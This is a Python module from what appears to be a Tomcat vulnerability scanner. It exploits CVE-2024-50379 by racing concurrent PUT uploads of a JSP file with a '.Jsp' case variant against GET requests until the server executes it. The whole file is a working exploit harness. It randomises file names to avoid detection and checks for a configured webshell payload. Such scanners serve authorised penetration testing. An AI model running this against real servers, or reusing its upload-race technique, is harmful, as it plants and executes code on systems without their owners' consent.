# -*- coding: utf-8 -*-
# @File    : cve_2024_50379.py
# @Project : TomcatScan
"""CVE-2024-50379：Apache Tomcat 条件竞争致远程代码执行漏洞检测。"""

import logging
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse

from colorama import Fore, Style

from common.common import get_shell_content
from common.http_client import HttpClient
from common.scan_utils import build_probe_jsp, generate_random_string

logger = logging.getLogger(__name__)

CVE_ID = "CVE-2024-50379"
UPLOAD_NAME_COUNT = 2                # 每轮竞争使用的随机上传文件名数量
RACE_ROUNDS = 100                     # 默认竞争轮数（可由 CVE-2024-50379.race_rounds 覆盖）
MAX_WORKERS = 16                      # 默认并发线程上限（可由 CVE-2024-50379.workers 覆盖，最大 64）
REQUEST_TIMEOUT = 3                   # 默认单次请求超时时间（秒）
ROUND_DELAY = 0.0                     # 默认轮间延迟（秒）
PROBE_TOKEN_PREFIX = "wbtok-"


def _generate_upload_names(count=UPLOAD_NAME_COUNT):
    """
    每次检测随机生成若干个 8 位十六进制文件名，避免固定文件名暴露特征。

    参数:
        count (int): 生成的文件名数量

    返回:
        tuple[str, ...]: 形如 1a2b3c4d.Jsp 的随机文件名
    """
    return tuple(f"{generate_random_string(8)}.Jsp" for _ in range(count))


def _build_base_urls(url, config):
    """
    根据输入 URL 与配置生成待检测的协议基地址列表。

    参数:
        url (str): 目标 URL（可带或不带协议头）
        config (dict): 全局配置

    返回:
        list[str]: 形如 http://host:port 的基地址列表
    """
    raw = (url or "").strip()
    if not raw:
        return []
    if "://" not in raw:
        raw = "http://" + raw
    parsed = urlparse(raw)
    if not parsed.hostname:
        return []
    netloc = parsed.netloc
    try:
        explicit_port = parsed.port
    except ValueError:
        return []
    # URL 未显式指定端口时，使用配置中的 CVE-2024-50379.port
    if explicit_port is None:
        port = (config.get(CVE_ID) or {}).get("port")
        if port:
            netloc = f"{parsed.hostname}:{port}"
    schemes = [parsed.scheme] if parsed.scheme in ("http", "https") else ["http", "https"]
    return [f"{scheme}://{netloc}" for scheme in schemes]


def _race_options(config):
    """
    读取并收敛 CVE-2024-50379 的并发/轮次/超时/延迟配置。

    参数:
        config (dict): 全局配置

    返回:
        tuple: (workers, race_rounds, timeout, round_delay)
    """
    cve_config = config.get(CVE_ID) or {}

    def _int_opt(key, default, low, high):
        value = cve_config.get(key, default)
        if isinstance(value, bool) or not isinstance(value, int):
            return default
        return max(low, min(value, high))

    def _num_opt(key, default, low):
        value = cve_config.get(key, default)
        if isinstance(value, bool) or not isinstance(value, (int, float)):
            return default
        return max(low, float(value))

    workers = _int_opt("workers", MAX_WORKERS, 1, 64)
    race_rounds = _int_opt("race_rounds", RACE_ROUNDS, 1, 10_000)
    timeout = _num_opt("request_timeout", REQUEST_TIMEOUT, 0.1)
    round_delay = _num_opt("round_delay", ROUND_DELAY, 0.0)
    return workers, race_rounds, timeout, round_delay


def _race_rounds(base_url, payload, headers_put, headers_get, token, http_client,
                 executor, race_rounds, timeout, round_delay, workers=MAX_WORKERS):
    """
    在单个基地址上循环发起 PUT/GET 竞争请求，GET 200 且回显随机探针标记才判成功。

    参数:
        base_url (str): 目标基地址，如 http://127.0.0.1:8080
        payload (str): 上传的 JSP 探针内容
        headers_put (dict): PUT 请求头
        headers_get (dict): GET 请求头
        token (str): 探针期望回显的唯一标记
        http_client (HttpClient): 统一 HTTP 客户端
        executor (ThreadPoolExecutor | None): 共享请求线程池，None 时内部创建
        race_rounds (int): 竞争轮数
        timeout (int | float): 单次请求超时时间（秒）
        round_delay (int | float): 每轮之间的延迟（秒）

    返回:
        str | None: 验证通过的 URL，未命中返回 None
    """
    upload_names = _generate_upload_names()
    target_urls = [f"{base_url}/{name}" for name in upload_names]
    logger.info(f"{Fore.CYAN}[*] {CVE_ID} 随机上传文件名: {', '.join(upload_names)}，目标地址: {base_url}{Style.RESET_ALL}")

    def do_put(target):
        try:
            response = http_client.put(target, data=payload, headers=headers_put, timeout=timeout)
            return response.status_code, target, "PUT", ""
        except Exception:
            return None, target, "PUT", ""

    def do_get(target):
        try:
            response = http_client.get(target, headers=headers_get, timeout=timeout)
            return response.status_code, target, "GET", response.text or ""
        except Exception:
            return None, target, "GET", ""

    own_executor = None
    if executor is None:
        own_executor = ThreadPoolExecutor(max_workers=workers)
        executor = own_executor
    try:
        for round_index in range(race_rounds):
            futures = []
            # 先提交 PUT，再提交 GET，尽可能压缩上传与访问之间的时间差
            futures.extend(executor.submit(do_put, target) for target in target_urls)
            futures.extend(executor.submit(do_get, target) for target in target_urls)
            for future in as_completed(futures):
                status, target, method, text = future.result()
                if method == "GET" and status == 200 and token and token in text:
                    # 必须命中随机探针回显，避免把普通 200 页面误判为利用成功
                    for pending in futures:
                        pending.cancel()
                    return target
            if round_delay > 0 and round_index + 1 < race_rounds:
                time.sleep(round_delay)
    finally:
        if own_executor is not None:
            own_executor.shutdown(wait=True)
    return None


def check_cve_2024_50379(url, config, http_client=None, executor=None):
    """
    检测目标是否存在 CVE-2024-50379 条件竞争漏洞。

    检测使用带随机唯一标记的探针 JSP，GET 返回 200 且正文回显该标记才判定成功。

    参数:
        url (str): 目标 URL
        config (dict): 全局配置
        http_client (HttpClient | None): 统一 HTTP 客户端；None 时按配置创建
        executor (ThreadPoolExecutor | None): 全局共享请求线程池；None 时本地创建

    返回:
        tuple: (是否成功, 漏洞类型, 验证通过的 URL)
    """
    cve_config = config.get(CVE_ID) or {}
    if not cve_config.get("enabled", True):
        logger.info(f"{Fore.YELLOW}[-] 已跳过 {CVE_ID} 检测（配置中已关闭）{Style.RESET_ALL}")
        return False, None, None

    # 校验内嵌 shell 载荷非空（配置一致性要求；验证阶段使用独立探针 JSP）
    if not get_shell_content(config):
        logger.error(f"[-] 未读取到 shell 载荷，跳过 {CVE_ID} 检测")
        return False, None, None

    if http_client is None:
        http_client = HttpClient.from_config(config)
    workers, race_rounds, timeout, round_delay = _race_options(config)
    token = f"{PROBE_TOKEN_PREFIX}{generate_random_string(16)}"
    probe_payload = build_probe_jsp(token)

    headers_put = {
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) "
                      "Chrome/41.0.2227.0 Safari/537.36",
        "Content-Type": "application/json"
    }
    headers_get = {
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) "
                      "Chrome/41.0.2227.0 Safari/537.36"
    }

    own_executor = None
    if executor is None:
        own_executor = ThreadPoolExecutor(max_workers=workers)
        executor = own_executor
    try:
        for base_url in _build_base_urls(url, config):
            logger.info(f"{Fore.GREEN}[+] 检查 {CVE_ID}: {base_url} ...")
            hit_url = _race_rounds(base_url, probe_payload, headers_put, headers_get, token,
                                   http_client, executor, race_rounds, timeout, round_delay, workers)
            if hit_url:
                logger.info(f"{Fore.GREEN}[+] 成功: Apache Tomcat {CVE_ID} 漏洞利用方式:{hit_url}")
                return True, CVE_ID, hit_url
    finally:
        if own_executor is not None:
            own_executor.shutdown(wait=True)

    logger.warning(f"{Fore.YELLOW}[-] 失败: {CVE_ID} 漏洞 Not Found: {url}{Style.RESET_ALL}")
    return False, None, None
